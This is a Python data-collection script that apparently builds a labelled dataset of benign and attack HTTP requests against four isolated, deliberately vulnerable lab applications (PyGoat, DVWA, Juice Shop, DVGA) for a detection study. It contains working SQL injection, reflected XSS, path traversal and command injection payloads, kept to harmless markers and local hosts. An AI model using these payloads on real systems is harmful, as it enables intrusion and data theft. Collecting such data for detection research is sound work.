"""Collect controlled requests from pinned, isolated upstream vulnerable apps.

Run inside diploma-lab-pygoat, never against a caller-supplied remote target.
Generator intent and response evidence are provisional, not human ground truth.
"""
from __future__ import annotations

import collections
import hashlib
import html
import http.cookiejar
import json
import re
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

OUT = Path('/tmp/diploma-lab-output')
BASES = {
    'pygoat': 'http://127.0.0.1:8000',
    'dvwa': 'http://diploma-lab-dvwa',
    'juice_shop': 'http://diploma-lab-juice-shop:3000',
    'dvga': 'http://diploma-lab-dvga:5013',
}
MARKER = 'LAB_CANARY_20261011'


def digest(value):
    return hashlib.sha256(value).hexdigest()


class SameOriginRedirect(urllib.request.HTTPRedirectHandler):
    def __init__(self, origin):
        self.origin = urllib.parse.urlsplit(origin).netloc

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        target = urllib.parse.urlsplit(newurl)
        if target.scheme != 'http' or target.netloc != self.origin:
            raise ValueError('Upstream redirect attempted to leave the fixed lab application')
        return super().redirect_request(req, fp, code, msg, headers, newurl)


class Client:
    def __init__(self, app):
        self.app = app
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.ProxyHandler({}), urllib.request.HTTPCookieProcessor(self.jar),
            SameOriginRedirect(BASES[app]))
        self.records = []

    def send(self, method, url, data=None, *, label='normal', family='navigation',
             workflow='', oracle=None, collect=True):
        if not url.startswith('/') or url.startswith('//'):
            raise ValueError('Only origin-form paths to fixed lab applications are allowed')
        headers = {'User-Agent': 'DiplomaControlledLab/1.0'}
        if isinstance(data, dict):
            body = urllib.parse.urlencode(data)
            headers['Content-Type'] = 'application/x-www-form-urlencoded'
        elif data is None:
            body = ''
        else:
            body = data
            headers['Content-Type'] = 'application/json'
        start = time.perf_counter()
        request = urllib.request.Request(BASES[self.app] + url, data=body.encode() if body else None,
                                         method=method, headers=headers)
        try:
            response = self.opener.open(request, timeout=15)
        except urllib.error.HTTPError as exc:
            response = exc
        with response:
            payload = response.read(2_000_000)
            status = response.code
            response_url = response.url
        text = payload.decode('utf-8', 'replace')
        key = json.dumps([method, url, body], ensure_ascii=False, separators=(',', ':')).encode()
        if collect:
            evidence = oracle(text, status) if oracle else {'outcome': 'workflow_response', 'pass': status < 400}
            self.records.append({
                'request_id': digest(key), 'method': method, 'url': url, 'body': body,
                'app': self.app, 'generator_intent': label, 'family': family,
                'workflow': workflow, 'label_status': 'provisional_human_review_pending',
                'oracle': evidence, 'response_status': status,
                'response_sha256': digest(payload), 'response_url': response_url,
                'response_body': text,
                'elapsed_ms': round((time.perf_counter() - start) * 1000, 3),
            })
        return text, status

    def csrf(self, page):
        text, _ = self.send('GET', page, collect=False)
        token = re.search(r'name=["\'](?:csrfmiddlewaretoken|user_token)["\'][^>]*value=["\']([^"\']+)', text)
        if not token:
            raise RuntimeError(f'{self.app}: CSRF token unavailable on {page}')
        return html.unescape(token.group(1))


def qurl(path, **values):
    return path + '?' + urllib.parse.urlencode(values)


def marker_output(text, status):
    # Input echo alone is insufficient: the marker must be a standalone output line.
    clean = html.unescape(re.sub(r'<[^>]+>', '\n', text))
    return {'outcome': 'shell_marker_stdout', 'pass': bool(re.search(r'(?m)^\s*' + MARKER + r'\s*$', clean)),
            'note': 'Only echo/printf marker commands; no filesystem or external targets'}


def xss_reflection(payload):
    return lambda text, status: {'outcome': 'unescaped_active_markup', 'pass': payload in text,
                                'note': 'HTML context evidence only; browser execution was not measured'}


def pygoat():
    c = Client('pygoat')
    token = c.csrf('/login/')
    _, status = c.send('POST', '/login/', {'username': 'labuser', 'password': 'LabPass2026!',
                                         'csrfmiddlewaretoken': token}, family='account_login',
                       workflow='Login as seeded ordinary lab user')
    c.send('GET', '/sql_lab', workflow='Open the SQL login exercise')
    for name, password in [('admin', 'correct-lab-password'), ('admin', 'wrong-password'), ('visitor', 'summer-trip')]:
        c.send('POST', '/sql_lab', {'name': name, 'pass': password, 'csrfmiddlewaretoken': c.csrf('/sql_lab')},
               family='sql_login', workflow='Submit ordinary username/password pair')
    for payload in ["anything' OR '1'='1", "x' OR 1=1-- ", "x' OR 'a'='a", "x' OR 2>1-- "]:
        c.send('POST', '/sql_lab', {'name': 'admin', 'pass': payload, 'csrfmiddlewaretoken': c.csrf('/sql_lab')},
               label='sqli', family='sql_login_boolean', workflow='Boolean SQL password bypass',
               oracle=lambda text, status: {'outcome': 'password_bypass', 'pass': 'Logged in as:' in text})
    for value in ['Facebook', 'Apple', 'Netflix', 'Travel planning', "O'Brien", 'select a theme', 'x < y']:
        c.send('GET', qurl('/xssL1', q=value), family='company_search', workflow='Search a company or ordinary free text')
    for payload in [f"<script>document.documentElement.dataset.lab='{MARKER}'</script>",
                    f'<img src="missing-local-image" onerror="this.dataset.lab=\'{MARKER}\'">',
                    f'<svg onload="this.dataset.lab=\'{MARKER}\'"></svg>']:
        c.send('GET', qurl('/xssL1', q=payload), label='xss', family='company_search_active_markup',
               workflow='Reflected active HTML marker', oracle=xss_reflection(payload))
    for value in ['@127.0.0.1 localhost +time=1 +tries=1', '@127.0.0.1 example.invalid +time=1 +tries=1']:
        c.send('POST', '/cmd_lab', {'domain': value, 'os': 'linux'}, family='dns_lookup',
               workflow='Local DNS query; no outbound network')
    for value in [f'@127.0.0.1 localhost +time=1 +tries=1; echo {MARKER}',
                  f'@127.0.0.1 localhost +time=1 +tries=1; printf "{MARKER}\\n"',
                  f'@127.0.0.1 localhost +time=1 +tries=1 | echo {MARKER}']:
        c.send('POST', '/cmd_lab', {'domain': value, 'os': 'linux'}, label='command_injection',
               family='dns_shell_separator', workflow='Injected shell prints harmless marker', oracle=marker_output)
    for path in ['/', '/sql', '/xss', '/cmd', '/insec_des', '/auth', '/ba']:
        c.send('GET', path, family='navigation', workflow='Browse lab documentation')
    return c.records


def dvwa():
    c = Client('dvwa')
    token = c.csrf('/setup.php')
    c.send('POST', '/setup.php', {'create_db': 'Create / Reset Database', 'user_token': token}, collect=False)
    token = c.csrf('/login.php')
    c.send('POST', '/login.php', {'username': 'admin', 'password': 'password', 'Login': 'Login', 'user_token': token},
           family='account_login', workflow='Login to the isolated seeded DVWA instance')
    c.send('POST', '/security.php', {'security': 'low', 'seclev_submit': 'Submit',
                                    'user_token': c.csrf('/security.php')}, collect=False)
    for value in ['1', '2', '3', '4', '5', '999']:
        c.send('GET', qurl('/vulnerabilities/sqli/', id=value, Submit='Submit'),
               family='user_lookup', workflow='Lookup an ordinary numeric user id')
    for value in ["0' OR 1=1-- -", "0' OR 'a'='a'-- -", "0' OR 2>1#"]:
        c.send('GET', qurl('/vulnerabilities/sqli/', id=value, Submit='Submit'), label='sqli',
               family='user_lookup_boolean', workflow='SQL predicate changes result rows',
               oracle=lambda text, status: {'outcome': 'multiple_database_rows', 'pass': text.count('First name:') >= 5})
    value = f"0' UNION SELECT '{MARKER}','probe'-- -"
    c.send('GET', qurl('/vulnerabilities/sqli/', id=value, Submit='Submit'), label='sqli',
           family='user_lookup_union', workflow='UNION returns a harmless constant',
           oracle=lambda text, status: {'outcome': 'union_constant_in_result_column', 'pass': 'First name: ' + MARKER in text})
    for value in ['Alice', 'Morgan', "O'Brien", 'Travel & lunch', 'x < y', 'select a theme']:
        c.send('GET', qurl('/vulnerabilities/xss_r/', name=value), family='greeting', workflow='Ordinary greeting text')
    for payload in [f"<script>document.documentElement.dataset.lab='{MARKER}'</script>",
                    f'<img src="missing-local-image" onerror="this.dataset.lab=\'{MARKER}\'">',
                    f'<svg onload="this.dataset.lab=\'{MARKER}\'"></svg>']:
        c.send('GET', qurl('/vulnerabilities/xss_r/', name=payload), label='xss', family='greeting_active_markup',
               workflow='Unescaped active greeting marker', oracle=xss_reflection(payload))
    for page in ['include.php', 'file1.php', 'file2.php', 'file3.php']:
        c.send('GET', qurl('/vulnerabilities/fi/', page=page), family='help_document', workflow='Select an intended include document')
    for page in ['../../lab-canary.txt', './../../lab-canary.txt', '../fi/../../lab-canary.txt',
                 '..%2f..%2flab-canary.txt']:
        c.send('GET', qurl('/vulnerabilities/fi/', page=page), label='path_traversal', family='include_parent_path',
               workflow='Read only seeded canary outside intended include directory',
               oracle=lambda text, status: {'outcome': 'outside_directory_canary_read', 'pass': MARKER in text})
    c.send('POST', '/vulnerabilities/exec/', {'ip': '127.0.0.1', 'Submit': 'Submit'},
           family='network_diagnostic', workflow='Ping loopback')
    for value in [f'127.0.0.1 -c 1; echo {MARKER}', f'127.0.0.1 -c 1 && echo {MARKER}',
                  f'127.0.0.1 -c 1 | printf "{MARKER}\\n"']:
        c.send('POST', '/vulnerabilities/exec/', {'ip': value, 'Submit': 'Submit'}, label='command_injection',
               family='ping_shell_separator', workflow='Injected shell prints harmless marker', oracle=marker_output)
    for path in ['/', '/instructions.php', '/security.php', '/about.php', '/vulnerabilities/sqli/', '/vulnerabilities/xss_r/']:
        c.send('GET', path, family='navigation', workflow='Browse DVWA and documentation')
    return c.records


def juice_shop():
    c = Client('juice_shop')
    for value in ['apple', 'banana', 'juice', 'lemon', 'orange', 'strawberry', 'shirt', 'bottle',
                  'Travel & lunch', "O'Brien", 'x < y', 'select a theme', 'coffee', 'paper', 'holiday', '']:
        c.send('GET', qurl('/rest/products/search', q=value), family='catalogue_search', workflow='Search shop product catalogue')
    for value in ["')) OR 1=1--", "')) OR 2>1--", "')) OR 'a'='a'--"]:
        c.send('GET', qurl('/rest/products/search', q=value), label='sqli', family='catalogue_boolean',
               workflow='SQL predicate expands catalogue query',
               oracle=lambda text, status: {'outcome': 'sql_query_returns_catalogue', 'pass': status == 200 and len(json.loads(text).get('data', [])) > 10})
    for email in ['alice@example.invalid', 'morgan@example.invalid', 'traveller@example.invalid']:
        c.send('POST', '/rest/user/login', json.dumps({'email': email, 'password': 'ordinary-incorrect-password'}),
               family='account_login', workflow='Single ordinary unsuccessful login, not password spraying')
    for value in ["' OR 1=1--", "' OR 'a'='a'--", "' OR 2>1--"]:
        c.send('POST', '/rest/user/login', json.dumps({'email': value, 'password': 'ordinary-incorrect-password'}),
               label='sqli', family='account_sql_boolean', workflow='SQL login bypass with incorrect password',
               oracle=lambda text, status: {'outcome': 'password_bypass', 'pass': status == 200 and 'authentication' in json.loads(text)})
    for path in ['/', '/rest/admin/application-configuration', '/rest/languages', '/api/Products',
                 '/rest/products/1/reviews', '/rest/products/2/reviews', '/rest/captcha', '/rest/track-order/12345']:
        c.send('GET', path, family='shopping_navigation', workflow='Shop configuration, reviews, captcha and order workflow')
    return c.records


def dvga():
    c = Client('dvga')
    def gql(query, **kwargs):
        return c.send('POST', '/graphql', json.dumps({'query': query}), **kwargs)
    for title, content in [('Weekend trip', 'Bring water and notebook.'), ('Shopping list', 'Apples, coffee and paper'),
                           ('Project notes', 'Select a theme for the presentation'), ('Book notes', "O'Brien writes about travel.")]:
        query = 'mutation { createPaste(title:' + json.dumps(title) + ',content:' + json.dumps(content) + ',public:false) { paste { id title content } } }'
        gql(query, family='create_private_paste', workflow='Create ordinary personal note')
    for query in ['{ pastes(public:false,limit:5) { id title content } }', '{ search(keyword:"Shopping") { __typename } }',
                  '{ pastes(public:false,filter:"Weekend trip") { id title } }', '{ systemDebug(arg:"aux") }',
                  '{ paste(id:1) { id title content } }', '{ search(keyword:"Project") { __typename } }']:
        gql(query, family='note_read_and_search', workflow='Read and search personal notes or inspect local process list')
    for value in ["__nomatch__' OR '1'='1", "__nomatch__' OR 1=1--", "__nomatch__' OR 2>1--"]:
        query = '{ pastes(public:false,filter:' + json.dumps(value) + ') { id title } }'
        gql(query, label='sqli', family='graphql_note_sql_filter', workflow='SQL filter predicate bypass',
            oracle=lambda text, status: {'outcome': 'predicate_returns_seeded_notes', 'pass': len(json.loads(text).get('data', {}).get('pastes', [])) > 0})
    for value in [f'aux; echo {MARKER}', f'aux | echo {MARKER}', f'aux; printf "{MARKER}\\n"']:
        gql('{ systemDebug(arg:' + json.dumps(value) + ') }', label='command_injection',
            family='graphql_process_shell_separator', workflow='Injected process argument prints harmless marker',
            oracle=lambda text, status: {'outcome': 'shell_marker_stdout',
                                       'pass': MARKER in json.loads(text).get('data', {}).get('systemDebug', '')})
    for path in ['/', '/about', '/my_pastes', '/public_pastes', '/graphiql']:
        c.send('GET', path, family='note_navigation', workflow='Browse note application screens')
    return c.records


def main():
    OUT.mkdir(parents=True, exist_ok=True)
    records = []
    failures = {}
    for app, collector in [('pygoat', pygoat), ('dvwa', dvwa), ('juice_shop', juice_shop), ('dvga', dvga)]:
        try:
            collected = collector()
            records.extend(collected)
            print(app, len(collected), flush=True)
        except Exception as exc:
            failures[app] = f'{type(exc).__name__}: {exc}'
            print(app, 'FAILED', failures[app], flush=True)
    (OUT / 'oracle_records.jsonl').write_text(''.join(json.dumps(r, ensure_ascii=False) + '\n' for r in records), encoding='utf-8')
    unique = {r['request_id']: r for r in records}
    queue = [{k: r[k] for k in ['request_id', 'method', 'url', 'body']} for r in unique.values()]
    # Deterministic pseudorandom order; application, class and oracle remain separate.
    queue.sort(key=lambda r: digest(('blind-order-v1' + r['request_id']).encode()))
    (OUT / 'review_requests.jsonl').write_text(''.join(json.dumps(r, ensure_ascii=False) + '\n' for r in queue), encoding='utf-8')
    summary = {'schema_version': 1, 'status': 'controlled_seed_pending_independent_review',
               'raw_requests': len(records), 'unique_visible_requests': len(unique), 'failures': failures,
               'by_app_class': {}, 'unique_by_class': {}, 'families_by_class': {}, 'oracle_by_outcome': {},
               'limitations': ['Generator intent is not independent human ground truth.',
                               'Controlled educational applications are not deployment traffic.',
                               'XSS evidence checks unescaped active markup, not browser execution.',
                               'Coverage differs by app; unsupported classes were not invented.',
                               'Do not use this development seed as the final test.']}
    for app in BASES:
        subset = [r for r in records if r['app'] == app]
        summary['by_app_class'][app] = dict(collections.Counter(r['generator_intent'] for r in subset))
    summary['unique_by_class'] = dict(collections.Counter(r['generator_intent'] for r in unique.values()))
    for label in sorted({r['generator_intent'] for r in records}):
        subset = [r for r in records if r['generator_intent'] == label]
        summary['families_by_class'][label] = {
            'applications': sorted({r['app'] for r in subset}),
            'collector_families': sorted({r['app'] + ':' + r['family'] for r in subset}),
            'note': 'Collector recipe families are not independent deployment populations; near-template audit still required.'}
    for outcome in sorted({r['oracle']['outcome'] for r in records}):
        subset = [r for r in records if r['oracle']['outcome'] == outcome]
        summary['oracle_by_outcome'][outcome] = {'total': len(subset), 'pass': sum(bool(r['oracle']['pass']) for r in subset)}
    summary['private_file_sha256'] = {p.name: digest(p.read_bytes()) for p in OUT.glob('*.jsonl')}
    (OUT / 'summary.json').write_text(json.dumps(summary, ensure_ascii=False, indent=2) + '\n', encoding='utf-8')
    print(json.dumps(summary, ensure_ascii=False, indent=2))


if __name__ == '__main__':
    main()
